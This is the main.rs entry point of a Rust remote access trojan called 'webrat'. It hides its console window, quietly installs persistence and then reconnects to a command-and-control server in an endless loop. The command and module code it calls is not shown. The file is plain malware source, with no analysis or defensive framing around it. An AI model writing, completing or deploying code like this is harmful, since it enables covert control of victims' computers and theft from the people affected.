// src/main.rs
mod config;
mod c2;
mod commands;
mod modules;
mod utils;

use config::Config;
use std::time::Duration;
use tokio::time::sleep;

#[tokio::main]
async fn main() {
    utils::hide_console();

    let cfg = Config::load();
    println!("[webrat] starting, c2={}", cfg.c2_url);

    modules::persistence::install_quiet();

    loop {
        match c2::connect(&cfg).await {
            Ok(_) => println!("[webrat] disconnected, reconnecting..."),
            Err(e) => eprintln!("[webrat] connect error: {e}"),
        }
        sleep(Duration::from_secs(cfg.reconnect_sec)).await;
    }
}
